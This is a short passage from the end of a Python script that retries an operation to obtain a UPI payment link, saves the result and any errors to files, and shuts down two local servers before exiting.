                (root / "latest_success.json").write_text(json.dumps(result, ensure_ascii=False, indent=2), encoding="utf-8")
                (root / "latest_link.txt").write_text(result.get("final_upi_link", ""), encoding="utf-8")
                print(f"[saved] {root}")
                return 0
        except Exception as exc:
            last_error = exc
            save(out_dir, "99_error", data={"error": type(exc).__name__ + ": " + str(exc)})
            print(f"[attempt {attempt}] failed: {exc}", file=sys.stderr)
        finally:
            for server in (in_server, br_server):
                if server is not None:
                    server.shutdown()
                    server.server_close()
    print(f"[failed] no successful UPI link; last_error={last_error}; saved={root}", file=sys.stderr)
    return 3


if __name__ == "__main__":
    raise SystemExit(main())
